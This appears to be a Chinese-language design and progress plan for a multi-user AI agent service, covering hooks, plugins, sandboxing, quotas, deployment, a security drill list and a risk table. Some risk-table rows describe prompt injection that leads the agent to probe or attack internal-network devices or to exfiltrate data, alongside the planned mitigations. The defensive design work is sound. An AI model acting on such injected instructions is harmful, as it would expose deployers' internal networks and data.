| T12.1 | `hooks/types.py` + `bus.py`：事件枚举（SessionStart、UserPromptSubmit、PreToolUse、PostToolUse、PostToolUseFailure、PermissionRequest、PermissionDenied、SubagentStart/Stop、PreCompact/PostCompact、Stop）、matcher、outcome 合并规则（block 优先、modify 串行）、由 snapshot 构建；无 hook 时零开销 | 单测：合并优先级、matcher 命中、零开销路径 | ⬜ |
| T12.2 | `hooks/command.py`：stdin JSON / stdout JSON / exit 0·2 语义、超时（默认 10s）、`on_timeout: block\|allow`、stdout 大小限制、argv 直传不经 shell、脚本路径与可写性校验（§8.7） | 集成：阻断某工具、注入 context、两种超时策略；world-writable 脚本被拒 | ⬜ |
| T12.3 | hook 接入 loop 各挂点 + `HOOK_*` 事件 + `tool_call`/`audit_log` 记录；PreToolUse deny 时模型收到可理解原因 | e2e：`HOOK_BLOCKED` 出现在流上且模型正确解释 | ⬜ |
| T12.4 | `plugins/manifest.py` + `discover.py`：`.vanilla-plugin/plugin.json` 校验（name/version/min_service_version/skills/agents/mcpServers/hooks/tools/pythonEntryPoints）、`config/plugins.yaml` 的 enabled/trusted、资源标签归属 | 单测：版本不满足拒装、trusted=false 时忽略 entry point、manifest 引用越界报错 | ⬜ |
| T12.5 | `plugins/registrar.py` + `loader.py`：`register(registrar)` 协议（add_tool/add_hook/add_skill_source/add_mcp_server），贡献全部进 snapshot；reload = 快照替换，**在跑的 run 不受影响** | 集成：带自定义工具的 fixture 插件；reload 前后同一 run 继续且工具集不变 | ⬜ |
| T12.6 | 示例插件（command hook + skill + MCP server 声明各一）+ `docs/plugins.md`（评审清单：什么改动需要 trusted、hook 能拿到什么数据） | 端到端装配并演示 | ⬜ |

### M13 上下文管理与硬化

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T13.1 | 精确 token 预算：按 provider usage 校准估算、`context_window` 水位、超限前预检；`settings.yaml` 提供 window/阈值 | 单测：水位单调、估算偏差 <15%（对照 usage fixture） | ⬜ |
| T13.2 | `agent/compaction.py`：阈值触发（默认 80%）+ 手动 `/compact`、保留 pinned 首条 + 最近 N 轮、摘要写 `compaction` 表 + `CONTEXT_COMPACTED`、PreCompact hook | 集成：长对话压缩后仍能正确续答；`event_log` 不被破坏 | ⬜ |
| T13.3 | tool 输出治理：per-tool 字节上限（snapshot）、spill artifact + 前端"查看完整输出"、敏感字段 redact | 单测 + 手动 | ⬜ |
| T13.4 | 用量与配额（开放注册的兜底闸门，§8.10）：`/usage/summary`（当前用户 + 预算余量）、per-user `daily_token_budget`（CLI 改）超限 → run failed + 事件、per-user `max_concurrent_runs`（默认 1）、**`global_hourly_tokens` 账户级熔断**（跨用户聚合，超限后所有新 run 直接 429 且发 `ERROR` 事件 + `audit_log`）、**`sandbox.max_live_containers` + LRU 空闲回收 + 超限 429** | e2e：三层上限各自的触发路径；关键用例 —— "10 个用户各自不超 per-user 预算但合计击穿 `global_hourly_tokens`" 时第 11 个 run 被拒（这条是单 key 架构的存在性测试，不许省略） | ⬜ |
| T13.5 | 稳定性：错误码表收口、`event_log` retention 裁剪、`scripts/db_backup.py`（stdlib sqlite3 backup API）、优雅关闭（等 run 落终态；pending interrupt 保留可恢复）、reload 与关闭时的快照语义文档化 | 集成 + 重启演练：无悬挂 run 假状态、备份可读 | ⬜ |
| T13.6 | 部署：按 §8.4 的形态 —— **service 作为宿主机进程**（`deploy/vanilla-agent.service` systemd 单元 + `uv run uvicorn --workers 1`，靠它经 `docker` CLI 驱动沙箱），`docker-compose.yml` 只含 web（+ 可选示例 MCP server 与反代）；**不出现 `/var/run/docker.sock` 挂载**。`.env.example`、`README` 快速开始、`Makefile` 全目标；web 侧只访问 service 的 HTTP 面。**部署文档必须把"要不要公网开放注册"写成显式的、需要部署者确认的一步**（`config-check` 在 `registration.open=true` 且监听非 loopback 时报 error，§8.11），并说明 `sandbox.network_mode` 三档各自的暴露面（缺省 `none`；`per_user_bridge` 是**需要显式开启的放宽**，代价 = 沙箱可达同网段内网设备，开启前要在 `docs/deploy.md` 里勾选确认） | 干净机器：`systemd` 起 service + `docker compose up` 起 web → 端到端对话；`grep -r docker.sock deploy/` 无命中；`--workers 1` 与 §12 单进程约束一致；`kill -HUP` 后配置生效且 run 不中断；公网模拟监听 + open=true 时 `config-check` 报错 | ⬜ |
| T13.7 | 安全审查：逐条核 §8（越权、symlink、SSRF、secret 泄漏、CSRF、bypass policy、**配置目录写权限演练**：以 service 身份尝试改 `config/permissions.yaml` 应失败）。r3 新增三项演练：① **无 admin 的越权面** —— 枚举所有返回数据的端点，断言不存在可用他人 id 作参数的查询（`/capabilities` 外一律按 principal 取数）；② **注册滥用演练** —— 脚本批量注册 50 账号并各起 1 个 run，验证 per-IP 限速、`max_live_containers`、`global_hourly_tokens` 三道闸门各自在预期位置拦住且错误可读；③ **网络模式演练（D8 之后的新形态）** —— 三档各跑一次，断言缺省即 `none`（不设任何 local 覆盖时容器 `getent hosts`/出网全失败）、`internal` 下出网失败、`per_user_bridge` 下跨用户仍不可达；**并跑一次"全程无网冒烟"**：在 `none` 下走完 建号→对话→read/write/grep/bash→工具审批 的完整链路，任何一步偷偷依赖网络（镜像缺工具、pip 拉包、DNS 查询）都算缺陷；同时确认 `http_fetch`（host 侧，不受容器网络模式约束）的不对称已写进文档（T6.7） | 三项演练各有可重复脚本；findings 清零或转为新 TODO | ⬜ |

### 延后（v1.1+，不在本计划审批范围）

管理控制台（**当前架构下无对应 API，若要做得先推翻 ADR-015**）、后台 bash 任务与 `bash_output`、MCP resources、跨 run 长期记忆、worktree 隔离、OTel/Langfuse 追踪、多节点调度、配置变更的 git-PR 自动化（现在只给建议片段）。

---

## 10. 测试与质量策略

| 层 | 做法 |
|---|---|
| 配置 | `tests/fixtures/configs/` 下多套目录（valid/冲突/缺 env/引用不存在的工具/world-writable/明文密钥），`make config-check` 与 pytest 双跑；reload 不撕裂快照有专门用例 |
| 模型 | `ScriptedModelClient` 让 loop 完全离线可测；`chat.completions` chunk 录成 fixture 测归一化；真实调用只在 `VANILLA_RUN_LIVE=1` 的 smoke 脚本 |
| 沙箱 | 单测用 `FakeSandbox`（断言 argv/env/timeout）；`@pytest.mark.docker` 打真实容器；无 daemon 自动 skip 并在报告里说明 |
| MCP | 官方 SDK 的 in-memory/stdio 示例 server 作 fixture |
| API/e2e | `httpx.AsyncClient(transport=ASGITransport)` + 内存 SSE 解析器，覆盖"发消息→工具→审批→终态→断线重放" |
| 前端 | `vitest`（reducer/store/sse 解帧）+ `tsc --noEmit` strict；Playwright 冒烟视时间在 M13 决定 |
| 静态 | `ruff check` + `ruff format --check` + **`pyright`**（2026-11-22 定案替换 mypy：编辑器与门同源；`[tool.pyright]` standard 起步、向 strict 逐步收紧；include=app+tests 比原 `mypy app` 覆盖面更大。复现性注意：pip `pyright` 是 shim，npm 载荷不在 uv.lock 哈希内，`uv sync` 时需网络一次；Node 本就是 web 侧硬依赖）；`make gen-ts` 漂移即失败；`make config-check` 纳入 lint 目标 |
| 覆盖目标 | `config/`、`agent/`、`permissions/`、`sandbox/`、`workspace/paths.py`、`auth/` ≥ 85%；§3 不变量每条 ≥1 用例（含第 7 条"零配置写入"用 grep 式守卫测试） |
| 回归护栏 | 每个 bug 先加失败用例；本文件验证列写具体命令，避免"看起来能跑" |

---

## 11. 运行形态

```
make dev            # uvicorn app.main:app --reload (:8000) + next dev (:3000)
make test           # pytest -q（docker 用例按可用性 skip）
make config-check   # 配置校验 + 密钥扫描 + 引用完整性（改配置后必跑）
make sandbox-build  # 构建沙箱镜像 vanilla-agent/sandbox:<tag>
make gen-ts         # 事件 DTO → web/src/types/generated
docker compose up   # 生产形态：service + web（config 目录只读挂载）
```

`./data/` 布局：`vanilla.db`（含 WAL）、`artifacts/<sha[0:2]>/<sha>`、`workspaces/<user_id>/`、`backups/`。
关键 env（部署面）：`OPENAI_API_KEY`、`SECRET_*`（供配置里 `${env:}` 引用）、`SESSION_COOKIE_SECURE`、`SESSION_TTL_DAYS`、`ALLOW_LOCAL_SANDBOX`、`CONFIG_ALLOW_LOCAL`、`SANDBOX_IMAGE`、`PUBLIC_BASE_URL`、`CONFIG_DIR`/`REPO_ROOT`、`LISTEN_ADDR`（T1.6 新增消费者：config-check 的 §8.11 监听闸门；T13.6 的 systemd unit 须与 uvicorn `--host` 同步导出它）。
**没有 `SECRET_MASTER_KEY`**（r1 里为 per-user secret 表加密而设，配置不入库后不再需要）。
**也没有 `SESSION_SECRET` / cookie signing key** —— ADR-004 的会话是 opaque `token_urlsafe(32)` + DB 存 sha256 的**查表式**校验，不存在需要 HMAC 签名的载荷；T0.2 的 fail-fast 列表里不得出现它（曾经的 r2 初稿写了这条，属于设计自相矛盾，已删）。
**T0.2 已落地**：部署面 env 的读取收口在 `app/core/env.py`（字段白名单由 `tests/unit/test_env.py` 钉死）；上表中的 `PUBLIC_BASE_URL` 待其消费者出现时再加入。仓库根 `.env.example` 模板已提前落地（原属 T13.6 交付项；T0.4 的 hygiene 用例负责钉死"模板可跟踪、真值被忽略"）。

---

## 12. 风险与缓解

| 风险 | 影响 | 缓解 |
|---|---|---|
| 改配置要 reload/重启，迭代慢 | 运维摩擦、误以为改了没生效 | `kill -HUP <pid>` 即时生效（§7：不再有 HTTP reload 端点，因为无 admin 角色且开放注册）+ `python -m app.config dump` 显示 version/sources sha256 + run 记 `config_version` 可回查当时快照 + 日志打印 reload 结果；`config/README.md` 给"加一个能力要改哪几个文件"清单 |
| `config/` 写权限成为新的提权面（等价于改权限规则） | 一次误配（world-writable、容器可写挂载）= 能力可被篡改 | §8.7：只读挂载 + 属主检查 + world-writable 拒绝启动 + CI `config-check`；T13.7 演练"以 service 身份改配置必须失败" |
| 多环境配置漂移（`*.local.yaml` 不入库） | 线上行为与仓库不一致、难复现 | local 覆盖需显式 `CONFIG_ALLOW_LOCAL=1`；snapshot 记录每个来源的 sha256 并写进 `run.params_json`；report 可 diff |
| 无法 per-user 定制能力，所有用户共享一套（r3 起连 role 都没有） | 多租户场景受限（明确接受） | 写进 §1.2 非目标；将来若要 → 按"分组→多 `ConfigSnapshot`"扩展（配置仍是文件，只是允许 `settings.groups.<name>` 覆盖 enabled 集合），而不是回到 DB 配置或应用内角色 |
| provider key 全局共享 → 花费无法按用户区分账户（**§13-D2 已确认接受**） | 计费/隔离诉求落空；更糟的是"一个用户的花费吃掉所有人的额度" | `usage` 按 user 记 token（归属可查，只是钱出自同一账户）；**`global_hourly_tokens` 账户级熔断 + per-user `daily_token_budget`**双层（§8.10，T13.4 有专门的多用户合计击穿用例）；若将来真需要按用户计费 → 必须重开 per-user 凭据，与 ADR-015 冲突，属重新决策 |
| 装配面在启动期变重（连 MCP、扫 skills/agents、建 hook 总线） | 启动变慢、单个坏 server 拖垮启动 | 连接超时 + 失败降级为 disabled（T11.2）、启动并行化、report 里明确列出失败项 |
| Docker daemon 不可用 → 工具全部失效 | 开发/部署断裂 | `Sandbox` protocol + `FakeSandbox`（测试）与 `LocalSandbox`（dev，显式 env 开启）；启动探测给明确错误 |
| **开放注册 × 一把 key × 每人一个容器**（§13-D3 的直接后果） | 陌生人批量开号 → 账户 token 被吃穿、宿主内存被容器耗尽、沙箱被拿去挖矿/当跳板 | 三道闸门（§8.10/§8.11）：注册 per-IP 限速与每日配额、`global_hourly_tokens` 熔断、`sandbox.max_live_containers` + LRU；`registration.open` 可关，且 `config-check` 在"公网监听 + open=true"时报 error，逼部署者显式确认 |
| **部署环境出网能力差异大**（公共 registry / 默认 PyPI 在部分环境不可达，需要 mirror 或代理） | `docker build`、容器内 `pip install`、`docker pull` 会在"网络明明已放开"的配置下静默失败，排障成本高 | mirror 源与基础镜像 tag 可配置注入（`apt_mirror`/`pip_index_url`/`base_image`，T6.3）+ 构建失败报错需指名失败源。缺省档 `none`（D8）下这条只影响 **build 期**与"显式开网络后"的运行期 |
| **放宽网络后沙箱可达同网段内网设备** | agent 经 prompt injection 可探测/攻击内网设备：路由器管理页、NAS、内网 HTTP 服务；这是"给容器开网络"最被低估的代价 | **缺省档为 `none`（D8）**，该风险仅在部署者显式改 `settings.yaml` + SIGHUP 后成立；bash 保持默认 `ask`；`http_fetch` 是 host 侧工具、不受容器网络模式约束，其 SSRF/allowlist 事实**写进文档不掩饰**（T6.7）；不在应用层假装做内网过滤 |
| **`none` 默认档的功能代价** | agent 不能 `pip install`/`npm i`/`git clone`；镜像缺的工具就是缺的；用户会看到"莫名其妙装不上依赖"的失败 | 工具链预烘焙进 `sandbox/image/Dockerfile`（T6.3）+ `docs/sandbox.md` 说明"加依赖 = 改 Dockerfile + `make sandbox-build`"；bash/命令失败时把 `ENETUNREACH`/`EAI_AGAIN` 翻译成"沙箱无网络，如需网络请改配置"的可读提示（T6.6）；网络模式是配置项不是运行时协商，切换要留审计 |
| 事件溯源数据膨胀 | DB 变大、重放变慢 | `visibility=internal` 分离、delta 批量落库（T2.3）、retention 裁剪（T13.5） |
| in-process run 监督与多 worker 冲突 | run 丢失/重复 | v1 强制单进程（启动时检测 `--workers>1` 即拒绝），ADR-014 |
| SSE 断线重放语义错乱 | UI 丢字/重复字 | cursor 全局单调 + 前端按 `(run_id,seq)` 去重 + `Last-Event-ID` 严格重放测试（T5.1） |
| 权限"自批"漏洞 | 提权 | 无 `always` 档、run 内不写规则文件、resolve 必须带用户身份、session grant 只在内存 + `audit_log`（T7.4/T8.2） |
| MCP/插件引入任意代码执行 | 服务权限泄漏 | trust 来自 `plugins.yaml`（需评审）+ command hook 无 shell + 脚本可写性校验 + 资源标签审计（T12.4/T12.5） |
| **mcp SDK 的依赖与导入面较大**（本仓库 37→61 包；client 入口会连带载入整个 `mcp.server` 代码树） | 传递依赖（含 `cryptography`，带原生绑定、历史 CVE 需跟踪）纳入长期审计；进程里存在我们不执行的 server 代码，误用面变大 | 影响可接受，**不设 import 级守卫**（该约束不可执行，见 ADR-007）。口径改为：不实现自己的 MCP server；`cryptography` 不作直接依赖；升级 mcp 前先看 `uv pip tree` 的增量与 `pyjwt[crypto]` 是否仍被 client 拉入 |
| prompt injection 通过抓取内容操纵工具 | 外泄/破坏 | §8.5 包裹标记 + 敏感工具默认 ask + SSRF 过滤 + 输出 redact |
| SQLite 写锁竞争 | 并发 run 下写延迟抖动；等待超过 `busy_timeout=5000ms` 时请求返回 5xx | 单写者 executor + WAL + busy_timeout + delta 批量落库 + per-user 并发上限 |
| **service 容器挂 `/var/run/docker.sock`** | socket == 宿主 root：service 一旦被攻陷即可起特权容器读走全部用户数据与 `vanilla.db`，§8.4 的跨用户隔离失效 | v1 让 service 跑在宿主机（systemd），compose 只装 web；必须容器化时改用受限 socket 代理 / 独立 rootless daemon（§8.4、T13.6） |
| **运行时数据与本地配置被误提交** | `pw_hash`、session token、对话正文、用户 agent 产物一旦进入 git 历史就长期可恢复，撤销成本远高于预防成本 | `.gitignore` 覆盖已落实（T0.1a）+ `git check-ignore` 守卫用例（T0.4）+ `config-check` 扫描未跟踪的 `*.local.yaml` |

---

## 13. 决策与开放问题

### 13.1 已决定（r3，2026-11-20 由用户确认；每条都能追溯到正文改动）

| # | 决定 | 落到哪 |
|---|---|---|
| **D1** | provider 只需 **`base_url` + `api_key` + `model_name` + 通用默认参数**（temperature/max_tokens/top_p/超时/重试/allowed_models）。**不接 Azure OpenAI**（api-version、deployment 路由、AAD token 都不实现） | ADR-001、§5 `settings.yaml`、T4.2 |
| **D2** | **凭据只有一把**（全局 env，`${env:OPENAI_API_KEY}` 引用）。接受"花费无法按用户区分账户" | ADR-001、ADR-015 代价句、§8.10、T13.4 |
| **D3** | **开放注册，且没有 admin 角色**（无邀请码、无首账号特权；`users.role` 取消；配额/禁用走运维 CLI） | ADR-004、ADR-011、§6、§7（无 `/admin/*`；reload→SIGHUP；`/config/report`→CLI；新增 `/capabilities`）、§8.2、§8.11、T1.8、T3.2、T3.3、T3.4、T13.7① |
| **D4** | `session` 授权存活边界**维持现定义**：同一 thread 内、进程重启或 reload（SIGHUP）即失效，不加额外 TTL | ADR-009、§4 `SessionGrantStore`、T7.4 |
| **D5** | **容器网络支持"设置为可访问"**（能力保留）：`settings.sandbox.network_mode` 三档；放宽档下必须每用户一张自定义网络（跨用户不可达与 `internal` 阻断出网都是 T6.4 的验收断言）；出网能力依赖部署环境，故 mirror 源可配置注入（主要影响 build 期） | ADR-005、§8.4、§12 风险行、T6.3、T6.4、T6.7、T13.7③ |
| **D8** | **缺省档 = `none`（最严，连内部 DNS 都不要）** —— 原则：默认状态不应把同网段内网设备纳入 agent 的可达面，开网络必须是显式、可审计的决定。连带三条硬要求：① 镜像必须预烘焙工具链（运行期装不了包）；② `none` 下网络类失败要被翻译成可读提示（T6.6）；③ 必须有一条"全程无网冒烟"，防止功能偷偷依赖网络（T13.7③）。放宽到 `internal`/`per_user_bridge` = 改 `settings.yaml` + `kill -HUP`，即每次开网络都是一次有记录的配置变更 | ADR-005、§5、§8.4、§12 两行、T1.5、T6.3、T6.4、T6.6、T13.7③ |
| **D6** | **配置变更工作流维持现设计**：审批时给"建议规则 YAML 片段"供人工提交，不做自动生成 patch 文件、不做 PR 自动化 | ADR-009、T7.5、T8.5 |

### 13.2 仍开放（不阻塞 M0，但都带明确的"什么时候必须回答"）

7. **`event_log` 保留期与 thread 导出**（JSON/Markdown）。→ 影响 T13.5；回答时机：retention 实现前。
8. **`cost_usd` 是否需要单价表**（provider 定价随模型变化）；v1 可只报 token。→ 影响 T13.4；回答时机：做 `/usage/summary` 时。
9. **公网部署时注册是否需要额外门禁**（邮箱验证 / 域名 allowlist / 手工审批首账号）。当前只有 per-IP 限速与每日配额（§8.11）——那是"减缓批量开号"，不是"只有真人能注册"。如果这服务会暴露到公网，这一条必须回答；只在受信任内网用可以先不答。→ 影响 T3.3/T3.4。
10. ~~部署环境的内网信任度假设~~ **已由 D8 关闭**：缺省档定为 `none`，放宽需显式改配置 + SIGHUP。衍生事项 —— "哪些工具链必须预烘焙进镜像"变成 `docs/sandbox.md` 里一份要长期维护的清单（T6.3），不再是"agent 自己 pip install 就行"的乐观假设。

### 13.3 此前轮次已关闭（保留以便追溯编号）

| # | 结论 | 落到哪 |
|---|---|---|
| **D7** | 部署形态：service 跑**宿主机**、`docker-compose.yml` 只装 web、**不挂 `/var/run/docker.sock`**（socket == 宿主 root）。将来若必须容器化 service，需单独评估受限 socket 代理，届时 T6.4 的沙箱交互层要回头适配 | ADR-005、§8.4、T13.6 |
| C1 | 首次提交前的仓库卫生：`.gitignore` 加固 + 下限收紧已落地并进入首个提交（T0.1a ✅）。遗留提醒：**空的 `service/tests/` 不被 git 跟踪**，第一个测试文件落地时才进版本库（T0.4 起自然产生） | §8.6、T0.1a、T0.4 |

---

## 14. 进度日志

> 这里只记**变更内容 + 在本文的落点**。决策理由、验证过程的叙述属于会话与评审记录，不写进仓库；仓库文件也不记录任何部署环境的具体信息（主机名 / IP / 资源规格 / 绝对路径 / 内网 mirror / 本地镜像名等）—— 规则见 CLAUDE.md「文档的隐私与可移植性」。

- **2026-11-17 r1**：初版规划，13 里程碑 / 69 TODO。四项选型：官方 mcp SDK、多用户 + 会话、Docker 沙箱隔离、前端 v1 = 聊天 + 审批（ADR-001…014）。
- **2026-11-20 r2**：装配面（skills / tools / subagents / MCP / plugins / permissions / hooks）全部改为仓库配置文件（ADR-015、§5）；DB 表 25→14（§6）；新增 M1 配置层；删除权限 `always` 档、`session` 授权改为进程内 TTL（ADR-009、§4）；里程碑 14 个。
- **2026-11-20 r2.1**（文档自审）：鉴权豁免改为显式白名单（§7）；CSRF 豁免登录/注册并明确 token 签发点（§8.3、T3.4）；`EventType` 改为合法 StrEnum 写法（§4）；删除无消费者的 `SESSION_SECRET`（§11）；部署形态定为 service 跑宿主机（§8.4、T13.6）；`.gitignore` 与依赖下限修正并入 T0.1；"空 `tests/` 时 pytest 退出码 5"写进验证门槛（T0.1/T0.4）。
- **2026-11-20 T0.1a ✅**：`.gitignore` 加固 + 依赖下限收紧到实际解析版本。验证见 T0.1a 行。
- **2026-11-20 r2.3 / T0.1b ✅**：新增 `pydantic-settings` / `pyyaml` / `mcp` 与 dev 工具链；补 `pytest-asyncio` 配置。验证见 T0.1b 行。
- **2026-11-20 r2.4**：撤销 T0.1c —— mcp 的 client 包在模块级 import server 代码树，import 级约束不可执行。结论落在 ADR-007 与 §12。
- **2026-11-20 r3**：六项开放问题定案（§13.1 D1–D6）。provider 仅 `base_url`/`api_key`/`model_name` + 通用参数、不接 Azure（ADR-001）；凭据全局一把（§8.10）；**开放注册且无 admin 角色**（ADR-004、§6、§7、§8.2、§8.11）；`session` 授权维持 thread 内（D4）；容器网络三档可配（D5）；配置变更维持"建议片段"（D6）。运维动作改走 shell（SIGHUP + CLI），用户侧新增脱敏 `GET /capabilities`。
- **2026-11-20 r3.1（D8）**：沙箱网络**缺省档定为 `none`**（§5、§8.4、T1.5 / T6.3 / T6.4 / T6.6 / T13.7③）。连带三条要求：镜像预烘焙工具链、网络失败可读化、必须有一条"全程无网冒烟"。§13 重组为 13.1 / 13.2 / 13.3。
- **2026-11-20 r3.2**：清除本文中的部署环境指纹与决策过程叙述，§14 重写为本变更索引；相应规则写入 CLAUDE.md。
- **2026-11-20 r3.3 / T0.2 ✅**：`app/core/env.py` 部署面 env 收口（白名单 + fail-fast + 路径锚定 `REPO_ROOT` + `.env` 装载）。验证见 T0.2 行。
- **2026-11-22 r3.4 / T0.3 ✅**：M0 基础设施四件套 `app/core/{ids,clock,errors,logging}.py`（UUIDv7 单调 id / 可注入时钟 / AppError 层级与 HTTP 信封 handler / 结构化 JSON 日志 + request id + secret 脱敏）。验证见 T0.3 行。衍生事项已并入 T0.4（`.gitignore` 补 coverage 产物）。
- **2026-11-22 r3.5 / T0.4 ✅**：仓库根 `Makefile`（lint/test/dev/config-check/sandbox-build/gen-ts，未来目标带守卫）+ `tests/unit/test_repo_hygiene.py` 三层卫生断言 + `.gitignore` 补 coverage 产物。验证见 T0.4 行。
- **2026-11-22 r3.6**：静态类型门 **mypy → pyright**（用户定案）：dev 依赖替换、`[tool.pyright]`（standard 模式，include=app+tests）、Makefile lint 目标跟随；现库两目录 0 错误。理由与复现性注意见 §10 静态行。历史 TODO 验证栏中的 mypy 记录不改写（那是当时实际执行的命令）。
- **2026-11-23 r3.7 / T0.5 ✅（M0 收官）**：`docs/architecture.md` 成文并通过人工评审 —— plan 之外的稳定系统描述（形态/不变量/配置面/事件与 API 协议/安全姿态/边界契约），头部定义与 plan 的 drift 规则。M1 起：契约变更先改 plan，再同步 architecture.md。
- **2026-11-23 r3.8 / T1.1 ✅**：`app/config/schema.py` 配置层字段词汇表（六文件根模型 + skill/agent frontmatter；strict+forbid+frozen；`*Input` 枚举别名；SecretStr；闭集工具目录与硬上限常量；决策性默认值 D8/§8.10/§8.11/ADR-007/009/010 落点）。验证细节见 T1.1 行。遗留评审点一条：`permissions.allowed_modes` 缺省不含 `bypass`（本项自订，同 D8 姿态）。
- **2026-11-23 r3.9 / T1.2 ✅**：`app/config/loader.py` + `app/config/issue.py` —— 读/展开/校验/收集四段流水线，`ConfigIssue` 一次报全（§4 四字段原样，`issue.py` 独立模块、snapshot 再导出）；`${env:}` 单遍展开 + `${file:}` 指名拒绝 + 空值拒绝且不回显；`plugins[].path`/command hook `target` 词法收束在 config 目录内；SafeLoader + 重复键拒绝；`LoadedConfig.sources` 携 sha256 供 T1.3 快照。六套 `tests/fixtures/configs/` 目录 + 30 用例，全套 326 passed、config 覆盖 99%。验证细节见 T1.2 行。
- **2026-11-23 r3.10 / T1.3 ✅**：`app/config/snapshot.py` —— `ConfigSnapshot`（frozen，version/loaded_at(clock)/sources sha256/六模型/存活 warnings，`validate()` 收两条 cross-file mode 冲突）+ `ConfigStore`（无锁读 `current`；写路径全过锁；`swap()` 全绿才原子替换且强制 version 恰好 +1；`reload()` 失败保留旧快照、异常收进 `ReloadReport`；`bootstrap()` fail-fast）。`ConfigIssue` 由 snapshot re-export（类对象唯一住 issue.py）。`CONFIG_PERMISSIVE` 消费点移交 T1.8。18 用例、全套 344、config 层覆盖 99%（仅 loader 通用 OSError 防御 3 行未覆盖）。验证细节见 T1.3 行。
- **2026-11-23 r3.11 / T1.4 ✅**：`app/config/merge.py` + loader 的 `*.local.yaml` 覆盖层（`load_local_overlays`/`OverlayBundle`，与 roster 共用摄取管线）——权限规则/hooks/MCP server 并集 + 逐条 `Origin` 溯源；四类同名冲突跨源 error（同源重复合法）；未注册 error、disabled warning；`PluginContribution` 类型级禁 policy/default_mode；local 整文档替换、gate 关时 warning 不静默；`ConfigSnapshot` 增 origins 且 `__post_init__` 强制对齐。`CONFIG_ALLOW_LOCAL` 接线 → T1.8；contributions 生产者 → T12.5；skills/agents 目录扫描并入冲突空间 → T9.2/T10.1。18 用例、全套 363、config 覆盖 99%。验证细节见 T1.4 行。
- **2026-11-24 r3.12 / T1.5 ✅**：`config/` 初版九文件（六根 YAML + 示例 skill `summarize-file` + 示例 agent `reader` + README 职责/改动清单）；缺省姿态显式钉死：`network_mode: none`（D8）、写类工具关、http_fetch deny-all、`disallow_bypass: true`、allowed_modes 无 bypass、`${env:}` 引用仅 `OPENAI_API_KEY`（D2）。`tests/unit/test_shipped_config.py` 对真实目录跑完整管线（8 用例，零 findings 装配）。"make config-check 通过"按 T0.4 设计现为 SKIP，T1.6 落地自动转硬门槛；§8.11 非 loopback 报 error 为 T1.6 项。全套 371 passed。验证细节见 T1.5 行。
- **2026-11-24 r3.13 / T1.6 ✅**：`app/config/check.py` + `python -m app.config check|dump` CLI + `app/__main__.py` 哨兵（`make config-check` 自此为硬门槛，Makefile 零改动）。分层：核心管线复用（audit 模式占位符填充未设 env 引用 + warning 点名）→ 明文密钥逐行扫描（含 *.local.yaml 与注释；sk-/PEM/JWT 全类型、长 base64 仅 YAML；`config-check:ignore` 本行逃生）→ 引用完整性（skill 只可引用已启用工具/注册 server；`mcp__<srv>__*` 通配按字面 server 段校验；agent model/mode 边界前移；plugin 目录/hook 脚本存在性）→ §8.11 监听闸门（open+非 loopback=error、未声明=warning）→ §8.10b 定值 warning → config/ 未知文件 warning → `.env` 近似 typo error（**T0.2 遗留项 5 关闭**）。core/env 增 `LISTEN_ADDR`（白名单 10→11，§11 同步）、`read_dotenv`、`default_dotenv_path` 公开。29 用例、全套 405；仓库真实 config/ 通过（0 error + open 注册可见性 warning）。验证细节见 T1.6 行。
- **2026-11-24 r3.14 / T1.7 ✅**：`app/config/trust.py` —— §8.7 信任边界一检测器两口径：`ConfigStore.bootstrap/reload` 错误即拒绝（dev 开关降级为 DEV MODE 响亮 warning、无第二跳过开关），config-check 聚合单条 warning（开发机 lint 不炸、部署面可见）。检测：config/ 全条目 world-writable/属主==服务 uid；command hook 另加存在/可执行/元字符。README「信任边界」节同步标红开发启动要求（CONFIG_ALLOW_LOCAL=1）。9 用例、全套 414、trust 93%、config 层 91%。验证细节见 T1.7 行。
- **2026-11-25 r3.15 / T1.8 ✅（M1 收官）**：装配面出口齐——`report` CLI（审计+合并视图+sources）、`/capabilities` 与 `/mcp/status` 只读端点（红线由响应模型构造性成立+原文正则扫零命中；`TOOL_METADATA` 为 T6.1 迁移锚、skills/agents 每请求扫盘为 T9/T10 快照索引前的 UI 预览——两处临时性均在 docstring 声明）、`SighupReloader`（合并、响亮日志、drain/pending；信号是唯一 reload 触发器，§7 无 HTTP 端点兑现）、无-admin 源码守卫用例。16 用例、全套 430、app/api 100%。验证细节见 T1.8 行。
- **待办**：**M1 完成**；下一项 M2 数据层（T2.1 SQLite 连接工厂起）；开放问题见 §13.2。
